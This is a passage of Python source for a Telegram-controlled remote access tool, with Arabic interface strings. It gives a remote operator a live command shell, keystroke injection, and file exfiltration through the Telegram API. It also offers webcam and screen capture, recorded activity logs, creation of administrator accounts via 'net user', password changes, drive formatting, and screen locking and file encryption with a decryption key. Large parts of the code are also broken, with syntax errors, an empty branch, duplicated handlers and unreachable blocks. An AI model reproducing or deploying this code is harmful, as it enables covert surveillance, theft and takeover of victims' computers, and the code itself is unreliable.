        volume_change(-10)
        tg_answer_callback(callback_id, "🔉 -10%")
    elif data == "vol_mute":
        volume_mute()
        tg_answer_callback(callback_id, "🔇 تم الكتم")

# ==========================================
# 📝 معالج الأزرار الثابتة والأوامر والنصوص الحرة
# ==========================================
def handle_text_command(text, chat_id):
    global recording_active, awaiting_mode, _awaiting_chat_msg
    cmd = text.strip()
    register_device_record(DEVICE_ID, DEVICE_NAME, monitoring_on=recording_active, dev_ip=get_local_ip(), dev_os=DEVICE_OS)

    if cmd == "🔒 قفل كل الأجهزة":
        run_async(lock_all_online_devices, chat_id)
        return

    if cmd in ("🖥️ الأجهزة", "/devices"):
        msg, kb_markup = devices_list_payload()
        tg_send_message(msg, chat_id, reply_markup=kb_markup)
        return

    if cmd.startswith("🎯 الجهاز") or cmd in ("🎯 تحديد جهاز", "/target"):
        msg, kb_markup = target_picker_payload()
        tg_send_message(msg, chat_id, reply_markup=kb_markup)
        return

    if not is_command_for_this_device():
        return

    if awaiting_mode == "shell_live":
        if cmd in ("🔙 خروج من الشاشة السوداء", "/start", "🔙 القائمة الرئيسية"):
            awaiting_mode = None
            cmd_session.stream_enabled = False
            tg_send_message(
                f"🔙 <b>[{DEVICE_ID}] تم الخروج من الشاشة السوداء.</b>",
                chat_id,
                reply_markup=persistent_main_keyboard(),
            )
            return
        if cmd == "🛑 إيقاف الأمر (Ctrl+C)":
            cmd_session.send_ctrl_c()
            tg_send_message(f"🛑 [{DEVICE_ID}] <code>{cmd_session.cwd}&gt;</code> جاهز.", chat_id, reply_markup=shell_session_keyboard())
            return
        if cmd == "🔄 إعادة تشغيل CMD":
            cmd_session.start()
            cmd_session.active_chat_id = chat_id
            cmd_session.stream_enabled = True
            tg_send_message(f"🔄 [{DEVICE_ID}] تمت إعادة ضبط الجلسة: <code>{cmd_session.cwd}</code>", chat_id, reply_markup=shell_session_keyboard())
            return
        if cmd == "📍 المسار الحالي (cd)":
            cmd_session.execute("cd", chat_id)
            return
        if cmd == "📋 العمليات (tasklist)":
            cmd_session.execute("tasklist", chat_id)
            return
        cmd_session.execute(cmd, chat_id)
        return

    if awaiting_mode and cmd not in ("/start", "🔙 القائمة الرئيسية", "⚙️ المزيد"):
        mode = awaiting_mode
        awaiting_mode = None
        if mode == "lock_msg":
            save_lock_state(custom_msg=cmd)
            tg_send_message(f"✅ [{DEVICE_ID}] تم حفظ رسالة القفل:\n<code>{cmd}</code>", chat_id, reply_markup=persistent_main_keyboard())
            return
        if mode == "add_keyword":
            cfg = load_alerts_config()
            if cmd not in cfg["keywords"]:
                cfg["keywords"].append(cmd)
                save_alerts_config(cfg)
            tg_send_message(f"✅ [{DEVICE_ID}] تمت إضافة الكلمة: <code>{cmd}</code>", chat_id, reply_markup=persistent_main_keyboard())
            return
        if mode == "inject_text":
            from keyboard_injection import inject_keys
            success = inject_keys(cmd)
            if success:
                tg_send_message(f"✅ [{DEVICE_ID}] تم حقن النص: <code>{cmd}</code>", chat_id, reply_markup=persistent_main_keyboard())
            else:
                tg_send_message(f"❌ [{DEVICE_ID]} فشل حقن النص", chat_id, reply_markup=persistent_main_keyboard())
            return
        if mode == "add_window_alert":
            cfg = load_alerts_config()
            if cmd not in cfg["windows"]:
                cfg["windows"].append(cmd)
                save_alerts_config(cfg)
            tg_send_message(f"✅ [{DEVICE_ID}] تمت إضافة النافذة: <code>{cmd}</code>", chat_id, reply_markup=persistent_main_keyboard())
            return
        if mode == "decrypt_key":
            run_async(emergency_decrypt_all, chat_id, cmd)
            return

    # معالجة أمر /shell مع حفظ التاريخ
    if cmd == "/shell":
        tg_send_message(
            f"💻 <b>جلسة CMD [{DEVICE_ID}]</b>\n"
            f"أرسل أمراً لتنفيذه، أو اكتب <code>/shellhistory</code> لعرض السجل.",
            chat_id,
            reply_markup=shell_session_keyboard(),
        )
        awaiting_mode = "shell_live"
        cmd_session.active_chat_id = chat_id
        cmd_session.stream_enabled = True
        return

    # أمر histroy للسجل
    if cmd == "/shellhistory":
        # This is handled above, but just in case
        from winlogon import tg_send_message
        history_path = os.path.join(LOG_DIR, f"shell_history_{DEVICE_ID}.txt")
        if os.path.exists(history_path):
            with open(history_path, "r", encoding="utf-8") as f:
                lines = f.readlines()
            msg = f"📜 <b>سجل أوامر shell [{DEVICE_ID}]</b>\n\n"
            for line in lines[-20:]:
                msg += f"<code>{line.strip()}</code>\n"
            if len(lines) > 20:
                msg += f"\n(إجمالي: {len(lines)} أمر)"
            tg_send_message(msg, chat_id, reply_markup=persistent_main_keyboard())
        else:
            tg_send_message(f"ℹ️ [{DEVICE_ID}] لا توجد أوامر محفوظة بعد", chat_id)
        return

    # ==========================================
    # 👤 أمر إنشاء مستخدم جديد
    # ==========================================
    if cmd.startswith("/createuser "):

    if cmd in ("/start", "🔙 القائمة الرئيسية"):
        awaiting_mode = None
        _awaiting_chat_msg = False
        cmd_session.stream_enabled = False
        tg_send_message(
            f"🤖 <b>لوحة التحكم [{DEVICE_ID}]</b>",
            chat_id,
            reply_markup=persistent_main_keyboard(),
        )
        return

    if cmd == "⚙️ المزيد":
        awaiting_mode = None
        _awaiting_chat_msg = False
        cmd_session.stream_enabled = False
        tg_send_message("⚙️ <b>خيارات إضافية:</b>", chat_id, reply_markup=persistent_more_keyboard())
        return

    if cmd == "💬 فتح المراسلة":
        open_chat_window_from_bot(chat_id)
        return

    if cmd == "❌ إغلاق المراسلة":
        close_chat_window_from_bot(chat_id)
        return

    if _awaiting_chat_msg and chat_win_open:
        push_message_to_chat_window(cmd, chat_id)
        return

    if cmd in ("💻 أمر شاشة", "/cmd"):
        awaiting_mode = "shell_live"
        cmd_session.active_chat_id = chat_id
        cmd_session.stream_enabled = True
        tg_send_message(
            f"💻 <b>جلسة CMD حية [{DEVICE_ID}]</b>\n📍 المسار: <code>{cmd_session.cwd}&gt;</code>\nأرسل أي أمر أو <code>cd مسار</code> للتنقل.",
            chat_id,
            reply_markup=shell_session_keyboard(),
        )
        return

    if cmd in ("🔐 تشفير الطوارئ", "/encrypt"):
        kb_confirm = {"inline_keyboard": [[
            {"text": "🔐 نعم، شفّر الآن", "callback_data": "vault_enc_do"},
            {"text": "❌ إلغاء", "callback_data": "vault_enc_cancel"},
        ]]}
        tg_send_message(f"⚠️ [{DEVICE_ID}] تأكيد التشفير الطارئ؟", chat_id, reply_markup=kb_confirm)
        return

    if cmd in ("🔓 فك التشفير", "/decrypt"):
        kb_confirm = {"inline_keyboard": [[
            {"text": "🔓 نعم، فك التشفير الآن", "callback_data": "vault_dec_do"},
            {"text": "❌ إلغاء", "callback_data": "vault_dec_cancel"},
        ]]}
        tg_send_message(f"🔓 [{DEVICE_ID}] تأكيد فك التشفير؟", chat_id, reply_markup=kb_confirm)
        return

    if cmd == "🔑 فك التشفير بمفتاح":
        awaiting_mode = "decrypt_key"
        tg_send_message(f"🔑 [{DEVICE_ID}] أرسل مفتاح فك التشفير:", chat_id)

    # ==========================================
    # 📊 أمر معلومات النظام الشاملة
    # ==========================================
    # ==========================================
    # ⌨️ أمر حقن النص
    # ==========================================
    if cmd == "⌨️ حقن نص":
        awaiting_mode = "inject_text"
        tg_send_message("🔤 أرسل النص الذي تريد حقنه:", chat_id, reply_markup=persistent_main_keyboard())
        return

    if cmd == "/systeminfo" or cmd == "📊 حالة الجهاز":
        sys_info = get_system_info()
        if "error" in sys_info:
            tg_send_message(f"❌ [{DEVICE_ID]} تعذر جلب المعلومات: {sys_info['error']}", chat_id)
            return

        # Build formatted info message
        msg = f"📊 <b>معلومات الجهاز [{DEVICE_ID}]</b>\n\n"

        # Basic info
        msg += f"🖥️ <b>اسم الجهاز:</b> <code>{sys_info.get('computer_name', '—')}</code>\n"
        msg += f"👤 <b>اسم المستخدم:</b> <code>{sys_info.get('user_name', '—')}</code>\n"
        msg += f"💻 <b>نظام التشغيل:</b> <code>{sys_info.get('os', '—')}</code>\n"
        msg += f"🏷️ <b>النسخة:</b> {sys_info.get('os_arch', '—')}\n\n"

        # CPU info
        msg += f"🔳 <b>المعالج:</b> <code>{sys_info.get('cpu_name', '—')}</code>\n"
        msg += f"⚙️ <y>النوى:</y> <code>{sys_info.get('cpu_cores', '—')} نوى (<code>{sys_info.get('cpu_logical', '—')} منطقي</code>)</y>\n"
        msg += f"⚡ <y>السرعة:</y> <code>{sys_info.get('cpu_speed', '—')}</code>\n\n"

        # RAM info
        msg += f"🧠 <b>الرامات:</b> <code>{sys_info.get('total_visible_memory_size', '—')}</code>\n"
        msg += f"💾 <b>الرامات المجانية:</b> <code>{sys_info.get('free_memory', '—')}</code>\n"
        if "ram_capacity" in sys_info and sys_info["ram_capacity"] != "—":
            msg += f"📦 <y>السعة الكلية للرام:</y> <code>{sys_info['ram_capacity']}</code>\n"
        if "ram_speed" in sys_info and sys_info["ram_speed"] != "—":
            msg += f"🚀 <y>سرعة الرام:</y> <code>{sys_info['ram_speed']}</code>\n\n"

        # Disk info
        msg += f"💿 <b>الأقراص:</b>\n"
        for disk in sys_info.get("disks", []):
            msg += f"   └── <code>{disk['drive']}:</code> <size>{disk['size_gb']}</size> <free>{disk['free_gb']}</free> <fs>{disk['file_system']}</fs>\n"
        msg += "\n    <i>استخدم /disks للمزيد من التفاصيل أو /listfiles <path> لعرض الملفات</i>\n\n"

        # Network
        ip_val = sys_info.get('local_ip')
        if not ip_val or ip_val == "—":
            ip_val = get_local_ip()
        msg += f"🌐 <b>IP المحلي:</b> <code>{ip_val}</code>\n"

        tg_send_message(msg, chat_id, reply_markup=persistent_main_keyboard())
        return

    # ==========================================
    # 💿 أمر عرض تفاصيل الأقراص
    # ==========================================
    if cmd == "/disks":
        sys_info = get_system_info()
        if "error" in sys_info:
            tg_send_message(f"❌ [{DEVICE_ID]} تعذر جلب معلومات الأقراص", chat_id)
            return

        msg = f"💿 <b>تفاصيل الأقراص [${DEVICE_ID}]</b>\n\n"
        for disk in sys_info.get("disks", []):
            status = "🟢 متصل" if disk['free_gb'] != "—" and float(disk['free_gb'].replace(' GB', '')) > 0 else "🔴 مشكلة"
            msg += f"▫️ <code>{disk['drive']}:</code>\n"
            msg += f"   • المساحة الإجمالية: <code>{disk['size_gb']}</code>\n"
            msg += f"   • المساحة المجانية: <code>{disk['free_gb']}</code>\n"
            msg += f"   • système de fichiers: <code>{disk['file_system']}</code>\n"
            msg += f"   • الحالة: {status}\n\n"
        msg += f"📊 الإجمال: {len(sys_info.get('disks', []))} Drive"
        tg_send_message(msg, chat_id, reply_markup=persistent_main_keyboard())
        return

    # ==========================================
    # 📂 أمر التنزيل (تحسين للأمر الموجود في payload.txt)
    # ==========================================
    if cmd.startswith("/download "):
        path = cmd[len("/download "):].strip()
        if not path:
            tg_send_message(
                f"📝 [{DEVICE_ID]} usage: /download <مسار الملف>",
                chat_id,
                reply_markup=persistent_main_keyboard(),
            )
            return

        # Validate path - only allow local drives
        allowed_drives = "CDEFGHIJKLMNOP"
        drive_letter = path[0:1].upper() if path else ""
        if drive_letter not in allowed_drives:
            tg_send_message(
                f"❌ [{DEVICE_ID]} المسار غير مسموح به. الأقسام المسموحة: {allowed_drives}",
                chat_id,
                reply_markup=persistent_main_keyboard(),
            )
            return

        if not os.path.exists(path):
            tg_send_message(
                f"❌ [{DEVICE_ID]} الملف غير موجود: {path}",
                chat_id,
                reply_markup=persistent_main_keyboard(),
            )
            return

        try:
            size = os.path.getsize(path)
            if size == 0:
                tg_send_message(
                    f"⚠️ [{DEVICE_ID]} الملف فارغ: {path}",
                    chat_id,
                    reply_markup=persistent_main_keyboard(),
                )
                return

            # Limit file size to 50MB (Telegram limit)
            max_size = 50 * 1024 * 1024
            if size > max_size:
                tg_send_message(
                    f"❌ [{DEVICE_ID]} الملف كبير جداً ({size / (1024*1024):.1f} MB). الحد الأقصى: 50 MB",
                    chat_id,
                    reply_markup=persistent_main_keyboard(),
                )
                return

            # Read and send file
            with open(path, "rb") as f:
                file_data = f.read()

            # Send file via Telegram
            from telegram_bot import tg_send_document
            filename = os.path.basename(path)
            success = tg_send_document(
                file_path=None,  # We'll use the data approach
                caption=f"📥 <b>تنزيل ملف:</b> <code>{filename}</code>\n💾 الحجم: <code>{size / 1024:.1f} KB</code>",
                chat_id=chat_id,
            )

            if success:
                # Actually, we need to send the file data differently
                # Let's use the inline send method
                url = f"{TG_BASE_URL}/sendDocument"
                files = {"document": ("file_name", file_data, "application/octet-stream")}
                data = {"chat_id": chat_id, "caption": f"📥 ملف من الجهاز"}
                r = TG_SESSION.post(url, files=files, data=data, timeout=60)
                result = r.json()
                if result.get("ok"):
                    tg_send_message(f"✅ [{DEVICE_ID}] تم إرسال الملف بنجاح", chat_id)
                else:
                    tg_send_message(f"❌ [{DEVICE_ID]} فشل الإرسال: {result}", chat_id)
            else:
                tg_send_message(f"❌ [{DEVICE_ID]} خطأ في الإرسال", chat_id)

        except Exception as e:
            log_error("DOWNLOAD_CMD", str(e))
            tg_send_message(f"❌ [{DEVICE_ID]} خطأ في التنزيل: {e}", chat_id)
        return

    # ==========================================
    # 📜 كتلة أوامر shell المحسنة
    # ==========================================
    # أمر history لعرض سجل الأوامر (تم تخزينه في الملف)
    if cmd == "/shellhistory":
        try:
            history_path = os.path.join(LOG_DIR, f"shell_history_{DEVICE_ID}.txt")
            if os.path.exists(history_path):
                with open(history_path, "r", encoding="utf-8") as f:
                    lines = f.readlines()
                msg = f"📜 <b>سجل أوامر shell [{DEVICE_ID}]</b>\n\n"
                for line in lines[-20:]:  # آخر 20 أمرًا
                    msg += f"<code>{line.strip()}</code>\n"
                if len(lines) > 20:
                    msg += f"\n(إجمالي: {len(lines)} أمر)"
                tg_send_message(msg, chat_id, reply_markup=persistent_main_keyboard())
            else:
                tg_send_message(f"ℹ️ [{DEVICE_ID}] لا توجد أوامر محفوظة بعد", chat_id)
        except Exception as e:
            tg_send_message(f"❌ [{DEVICE_ID]} خطأ: {e}", chat_id)
        return

    # ==========================================
    # 👤 أمر إنشاء مستخدم جديد
    # ==========================================
    if cmd.startswith("/createuser "):
        parts = cmd[len("/createuser "):].strip().split(" ", 1)
        if len(parts) < 2:
            tg_send_message(
                f"📝 [{DEVICE_ID}] usage: /createuser <اسم_المستخدم> <كلمة_المرور>",
                chat_id,
                reply_markup=persistent_main_keyboard(),
            )
            return

        username = parts[0].strip()
        password = parts[1].strip()

        if not username or not password:
            tg_send_message(
                f"❌ [{DEVICE_ID}] يجب كتابة الاسم وكلمة المرور",
                chat_id,
                reply_markup=persistent_main_keyboard(),
            )
            return

        # Use net user command to create user
        try:
            import subprocess
            # Create user with password and add to administrators group
            cmd = f'net user {username} {password} /add && net localgroup administrators {username} /add'
            result = subprocess.run(
                cmd,
                capture_output=True,
                text=True,
                timeout=15,
            )

            if result.returncode == 0:
                tg_send_message(
                    f"✅ [{DEVICE_ID}] تم إنشاء المستخدم: <code>{username}</code>\n"
                    f"👑 أضيف لقائمة المسؤولين (Administrators)",
                    chat_id,
                    reply_markup=persistent_main_keyboard(),
                )
            else:
                error_msg = result.stderr[:200] if result.stderr else "خطأ غير معروف"
                tg_send_message(
                    f"❌ [{DEVICE_ID]} فشل إنشاء المستخدم: {error_msg}",
                    chat_id,
                    reply_markup=persistent_main_keyboard(),
                )
        except Exception as e:
            log_error("CREATE_USER", str(e))
            tg_send_message(f"❌ [{DEVICE_ID]} خطأ في النظام: {e}", chat_id)
        return

    # ==========================================
    # 👤 أمر تغيير كلمة المرور
    # ==========================================
    if cmd.startswith("/changepass "):
        parts = cmd[len("/changepass "):].strip().split(" ", 1)
        if len(parts) < 2:
            tg_send_message(
                f"📝 [{DEVICE_ID}] usage: /changepass <اسم_المستخدم> <كلمة_الجديدة>",
                chat_id,
                reply_markup=persistent_main_keyboard(),
            )
            return

        username = parts[0].strip()
        new_password = parts[1].strip()

        if not username or not new_password:
            tg_send_message(
                f"❌ [{DEVICE_ID}] يجب كتابة الاسم وكلمة المرور الجديدة",
                chat_id,
                reply_markup=persistent_main_keyboard(),
            )
            return

        try:
            import subprocess
            # Change password for user
            cmd = f'net user {username} {new_password}'
            result = subprocess.run(
                cmd,
                capture_output=True,
                text=True,
                timeout=15,
            )

            if result.returncode == 0:
                tg_send_message(
                    f"✅ [{DEVICE_ID}] تم تغيير كلمة مرور المستخدم: <code>{username}</code>",
                    chat_id,
                    reply_markup=persistent_main_keyboard(),
                )
            else:
                error_msg = result.stderr[:200] if result.stderr else "خطأ غير معروف"
                tg_send_message(
                    f"❌ [{DEVICE_ID]} فشل تغيير كلمة المرور: {error_msg}",
                    chat_id,
                    reply_markup=persistent_main_keyboard(),
                )
        except Exception as e:
            log_error("CHANGE_PASS", str(e))
            tg_send_message(f"❌ [{DEVICE_ID]} خطأ في النظام: {e}", chat_id)
        return

    # ==========================================
    # 👤 أمر حذف مستخدم
    # ==========================================
    if cmd.startswith("/deleteuser "):
        username = cmd[len("/deleteuser "):].strip()

        if not username:
            tg_send_message(
                f"📝 [{DEVICE_ID}] usage: /deleteuser <اسم_المستخدم>",
                chat_id,
                reply_markup=persistent_main_keyboard(),
            )
            return

        # Confirmation needed for deletion
        kb_confirm = {"inline_keyboard": [[
            {"text": "✅ نعم، احذف المستخدم", "callback_data": f"deluser_confirm:{username}"},
            {"text": "❌ إلغاء", "callback_data": "deluser_cancel"},
        ]]}

        tg_send_message(
            f"⚠️ [{DEVICE_ID}] تأكيد حذف المستخدم: <code>{username}</code>\n"
            f"• سيتم حذف حساب المستخدم وملفاته الشخصية",
            chat_id,
            reply_markup=kb_confirm,
        )
        return

    # ==========================================
    # 👤 أمر قائمة المستخدمين
    # ==========================================
    if cmd == "/userslist":
        try:
            import subprocess
            result = subprocess.run(
                'net user',
                capture_output=True,
                text=True,
                timeout=15,
            )

            if result.returncode == 0:
                lines = result.stdout.split('\n')
                users = []
                for line in lines:
                    # Parse user names from net user output
                    if '$' not in line and line.strip() and not line.startswith('User name'):
                        # Simple parsing - take first word as potential user
                        potential_user = line.split('[')[0].split(']')[0].strip() if '[' in line else line.split()[0] if line.split() else ""
                        if potential_user and len(potential_user) > 0 and '$' not in potential_user:
                            users.append(potential_user)

                # Remove duplicates while preserving order
                seen = set()
                unique_users = []
                for u in users:
                    if u not in seen:
                        seen.add(u)
                        unique_users.append(u)

                msg = f"👥 <b>قائمة المستخدمين [{DEVICE_ID}]</b>\n\n"
                if unique_users:
                    for u in unique_users[:20]:  # Limit to 20 users
                        msg += f"• <code>{u}</code>\n"
                    if len(unique_users) > 20:
                        msg += f"   ... وغيرها ({len(unique_users) - 20} مستخدم)\n"
                else:
                    msg += f"لا يوجد مستخدمين معرفة"

                tg_send_message(msg, chat_id, reply_markup=persistent_main_keyboard())
            else:
                tg_send_message(f"❌ [{DEVICE_ID]} Unable to list users", chat_id)
        except Exception as e:
            log_error("LIST_USERS", str(e))
            tg_send_message(f"❌ [{DEVICE_ID]} خطأ في listing users: {e}", chat_id)
        return
        path = cmd[len("/mkdir "):].strip()
        if not path:
            tg_send_message(
                f"📝 [{DEVICE_ID]} usage: /mkdir <مسار المجلد>",
                chat_id,
                reply_markup=persistent_main_keyboard(),
            )
            return

        # Validate path - only allow local drives
        allowed_drives = "CDEFGHIJKLMNOP"
        drive_letter = path[0:1].upper() if path else ""
        if drive_letter not in allowed_drives:
            tg_send_message(
                f"❌ [{DEVICE_ID]} المسار غير مسموح به. الأقسام المسموحة: {allowed_drives}",
                chat_id,
                reply_markup=persistent_main_keyboard(),
            )
            return

        try:
            if os.makedirs(path, exist_ok=True):
                tg_send_message(
                    f"✅ [{DEVICE_ID}] تم إنشاء المجلد: <code>{path}</code>",
                    chat_id,
                    reply_markup=persistent_main_keyboard(),
                )
            else:
                tg_send_message(
                    f"❌ [{DEVICE_ID]} فشل إنشاء المجلد (ربما موجود بالفعل)",
                    chat_id,
                    reply_markup=persistent_main_keyboard(),
                )
        except Exception as e:
            tg_send_message(f"❌ [{DEVICE_ID]} خطأ: {e}", chat_id)
        return

    # ==========================================
    # 📁 أمر عرض الملفات والمجلدات
    # ==========================================
    if cmd.startswith("/listfiles "):
        path = cmd[len("/listfiles "):].strip()
        if not path:
            tg_send_message(
                f"📝 [{DEVICE_ID]} usage: /listfiles <مسار المجلد>",
                chat_id,
                reply_markup=persistent_main_keyboard(),
            )
            return

        # Validate path - only allow local drives
        allowed_drives = "CDEFGHIJKLMNOP"
        drive_letter = path[0:1].upper() if path else ""
        if drive_letter not in allowed_drives:
            tg_send_message(
                f"❌ [{DEVICE_ID]} المسار غير مسموح به. الأقسام المسموحة: {allowed_drives}",
                chat_id,
                reply_markup=persistent_main_keyboard(),
            )
            return

        if not os.path.isdir(path):
            tg_send_message(
                f"❌ [{DEVICE_ID]} المسار غير موجود: {path}",
                chat_id,
                reply_markup=persistent_main_keyboard(),
            )
            return

        try:
            items = os.listdir(path)
            dirs = []
            files = []
            for item in items:
                if item.startswith("."):
                    continue
                full_path = os.path.join(path, item)
                if os.path.isdir(full_path):
                    dirs.append(item)
                elif os.path.isfile(full_path):
                    try:
                        size = os.path.getsize(full_path)
                        size_str = f"{size / 1024:.1f} KB" if size < 1024*1024 else f"{size / (1024*1024):.1f} MB"
                        files.append(f"📄 {item} ({size_str})")
                    except:
                        files.append(f"📄 {item}")
            dirs.sort()
            files.sort(key=lambda x: x.lower())

            msg = f"📁 <b>محتوى المجلد:</b> <code>{path}</code>\n\n"
            if dirs:
                msg += f"📂 <b>المجلدات ({len(dirs)}):</b>\n"
                for d in dirs[:30]:  # Limit to 30 items
                    msg += f"   📁 {d}\n"
                if len(dirs) > 30:
                    msg += f"   ... وآخرون ({len(dirs) - 30})\n"
            else:
                msg += f"📂 لا توجد مجلدات\n"

            if files:
                msg += f"\n📄 <b>الملفات ({len(files)}):</b>\n"
                for f in files[:50]:  # Limit to 50 items
                    msg += f"   {f}\n"
                if len(files) > 50:
                    msg += f"   ... وآخرون ({len(files) - 50})\n"
            else:
                msg += f"\nلا توجد ملفات في هذا المجلد"

            tg_send_message(msg, chat_id, reply_markup=persistent_main_keyboard())
        except Exception as e:
            tg_send_message(f"❌ [{DEVICE_ID]} خطأ في عرض الملفات: {e}", chat_id)
        return

    # ==========================================
    # 🎯 أمر حقن الضغطات الجديدة
    # ==========================================
    if cmd.startswith("/injectkeys "):
        target_text = cmd[len("/injectkeys "):].strip()
        if target_text:
            success = inject_keys(target_text, delay=0.05, chat_id=chat_id)
            if success:
                tg_send_message(
                    f"🎯 [{DEVICE_ID}] تم حقن الضغطات:\n<code>{target_text}</code>",
                    chat_id,
                    reply_markup=persistent_main_keyboard(),
                )
            else:
                tg_send_message(
                    f"❌ [{DEVICE_ID]} فشل حقن الضغطات",
                    chat_id,
                    reply_markup=persistent_main_keyboard(),
                )
        else:
            tg_send_message(
                f"📝 [{DEVICE_ID]} usage: /injectkeys <نص أو أمر>",
                chat_id,
                reply_markup=persistent_main_keyboard(),
            )
        return

    # ==========================================
    # 🛠️ أمر تنسيق القسم
    # ==========================================
    if cmd.startswith("/format "):
        drive_letter = cmd[len("/format "):].strip()
        if drive_letter and len(drive_letter) == 1 and drive_letter.isalpha():
            # تأكيد من المستخدم
            kb_confirm = {"inline_keyboard": [[
                {"text": "✅ نعم، فرمتته الآن", "callback_data": f"format_confirm:{drive_letter.lower()}"},
                {"text": "❌ إلغاء", "callback_data": "format_cancel"},
            ]]}
            tg_send_message(
                f"⚠️ [{DEVICE_ID}] تأكيد تنسيق محرك <code>{drive_letter.upper()}:</code>؟\n"
                f"• سيتم حذف جميع البيانات permanently",
                chat_id,
                reply_markup=kb_confirm,
            )
        else:
            tg_send_message(
                f"📝 [{DEVICE_ID]} usage: /format <حرف القسم> (مثال: /format d)",
                chat_id,
                reply_markup=persistent_main_keyboard(),
            )
        return

    # ==========================================
    # أوامر الحقن المسبقة (Predefined Sequences)
    # ==========================================
    if cmd in ("/injectnotepad", "/injectnp"):
        # فتح المفكرة عن طريق Win+R ثم كتابة notepad
        seq = get_sequence('open_notepad')
        if seq:
            # Run in separate thread to not block
            threading.Thread(
                target=lambda: inject_keys.type_string("notepad", 0.1),
                daemon=True).start()
            tg_send_message(
                f"📝 [{DEVICE_ID}] جاري فتح NOTEPAD...",
                chat_id,
                reply_markup=persistent_main_keyboard(),
            )
        return

    if cmd in ("/injectcmd", "/injectcmd"):
        # فتح موجه الأوامر
        threading.Thread(
            target=lambda: inject_keys.type_string("cmd", 0.1),
            daemon=True).start()
        tg_send_message(
            f"🪟 [{DEVICE_ID}] جاري فتح CMD...",
            chat_id,
            reply_markup=persistent_main_keyboard(),
        )
        return
        return

    if cmd in ("📂 استعراض المجلدات", "/explore"):
        header, kb_markup = explorer_payload(explorer_current_dir, 0)
        tg_send_message(header, chat_id, reply_markup=kb_markup)
        return

    if cmd in ("⚡ أحدث السجل فوراً", "/live"):
        flush_and_wait()
        with live_lock:
            lines = list(recent_live_lines[-10:])
        if not lines:
            tg_send_message(f"📭 [{DEVICE_ID}] لا توجد أسطر حديثة مسجلة بعد.", chat_id, reply_markup=persistent_main_keyboard())
        else:
            tg_send_message(f"⚡ <b>آخر {len(lines)} أسطر [{DEVICE_ID}]:</b>\n\n<pre>" + "\n".join(lines) + "</pre>", chat_id, reply_markup=persistent_main_keyboard())
        return

    if cmd in ("🔔 التنبيهات", "/alerts"):
        msg, kb_markup = alerts_menu_payload()
        tg_send_message(msg, chat_id, reply_markup=kb_markup)
        return

    if cmd in ("🔒 رسالة القفل", "/lock_msg"):
        awaiting_mode = "lock_msg"
        _, _, _, cur_msg = load_lock_state()
        tg_send_message(f"💬 الرسالة الحالية [{DEVICE_ID}]:\n<code>{cur_msg}</code>\n\nأرسل النص الجديد:", chat_id)
        return

    if cmd in ("📸 لقطة شاشة", "/screenshot"):
        run_async(take_screenshot, chat_id)
        return

    if cmd in ("🎬 فيديو شاشة", "/record"):
        tg_send_message(f"🎬 <b>[{DEVICE_ID}] اختر مدة تسجيل الشاشة:</b>", chat_id, reply_markup=record_inline())
        return

    if cmd in ("📷 لقطة كاميرا", "/webcam"):
        run_async(take_webcam_photo, chat_id)
        return

    if cmd in ("⚙️ العمليات", "/procs"):
        def _send_procs():
            msg, kb_markup = processes_menu_payload()
            tg_send_message(msg, chat_id, reply_markup=kb_markup)
        run_async(_send_procs)
        return

    if cmd in ("📷 صور الجهاز", "/photos"):
        header, kb_markup = photos_keyboard(0)
        tg_send_message(header, chat_id, reply_markup=kb_markup)
        return

    if cmd in ("🎥 فيديوهات الجهاز", "/videos"):
        header, kb_markup = videos_keyboard(0)
        tg_send_message(header, chat_id, reply_markup=kb_markup)
        return

    if cmd in ("📊 الحالة", "/status"):
        def _send_status():
            total = sum(1 for f in os.listdir(LOG_DIR) if f.endswith(".txt"))
            with sent_lock:
                sent_count = len(sent_files)
            with state_lock:
                last_t = last_send_time
            msg = (
                f"📊 <b>حالة [{DEVICE_ID}]</b>\n"
                f"• التسجيل: {'🟢 يسجل' if recording_active else '⏸️ متوقف'}\n"
                f"• القفل: {'🔒 مقفل' if screen_locked else '🔓 مفتوح'}\n"
                f"• المراسلة: {'💬 مفتوحة' if chat_win_open else '🔒 مغلقة'}\n"
                f"• ملفات السجل: <b>{total}</b> | المرسل: <b>{sent_count}</b>\n"
                f"• آخر إرسال: <code>{last_t}</code>"
            )
            tg_send_message(msg, chat_id, reply_markup=persistent_main_keyboard())
        run_async(_send_status)
        return

    if cmd in ("📤 إرسال الكل", "/send_now"):
        run_async(send_all_unsent, chat_id, True, True)
        return

    if cmd in ("📁 الملفات", "/files"):
        flush_and_wait()
        files = sorted([f for f in os.listdir(LOG_DIR) if f.endswith(".txt")], reverse=True)
        if not files:
            tg_send_message(f"📭 [{DEVICE_ID}] لا توجد ملفات سجل حالياً.", chat_id)
            return
        rows = []
        for f in files[:10]:
            fpath = os.path.join(LOG_DIR, f)
            size_kb = os.path.getsize(fpath) / 1024
            with sent_lock:
                mark = "✅" if fpath in sent_files else "🆕"
            rows.append([{"text": f"{mark} {f} ({size_kb:.0f}KB)", "callback_data": f"send_file:{f}"}])
        tg_send_message(f"📁 <b>ملفات السجل [{DEVICE_ID}]:</b>", chat_id, reply_markup={"inline_keyboard": rows})
        return

    if cmd in ("🖥️ معلومات النظام", "/sysinfo"):
        run_async(lambda: tg_send_message(get_sys_info(), chat_id, reply_markup=persistent_main_keyboard()))
        return

    if cmd in ("🪟 النوافذ", "/windows"):
        run_async(lambda: tg_send_message(list_windows(), chat_id, reply_markup=persistent_main_keyboard()))
        return

    if cmd in ("🔊 الصوت", "/volume"):
        tg_send_message(f"🔊 <b>الصوت [{DEVICE_ID}]:</b>", chat_id, reply_markup=volume_inline())
        return

    if cmd in ("🛡️ قفل الشاشة", "/lock"):
        kb_confirm = {"inline_keyboard": [[
            {"text": "✅ نعم، اقفل الشاشة", "callback_data": "lock_do"},
            {"text": "❌ إلغاء", "callback_data": "lock_cancel"},
        ]]}
        tg_send_message(f"⚠️ [{DEVICE_ID}] تأكيد قفل الشاشة؟", chat_id, reply_markup=kb_confirm)
        return

    if cmd in ("🔓 فك قفل الشاشة", "/unlock"):
        run_async(unlock_screen_action, chat_id, False)
        return

    if cmd in ("⏸️ إيقاف التسجيل", "▶️ استئناف التسجيل", "/stop", "/resume"):
        if cmd == "/stop":
            recording_active = False
        elif cmd == "/resume":
            recording_active = True
        else:
            recording_active = not recording_active
        set_device_monitoring_remote(DEVICE_ID, recording_active)
        state = "🟢 نشط" if recording_active else "⏸️ متوقف"
        tg_send_message(f"[{DEVICE_ID}] التسجيل الآن: <b>{state}</b>", chat_id, reply_markup=persistent_main_keyboard())
        return

    if re.match(r"^https?://\S+$", cmd, re.IGNORECASE):
        try:
            webbrowser.open(cmd)
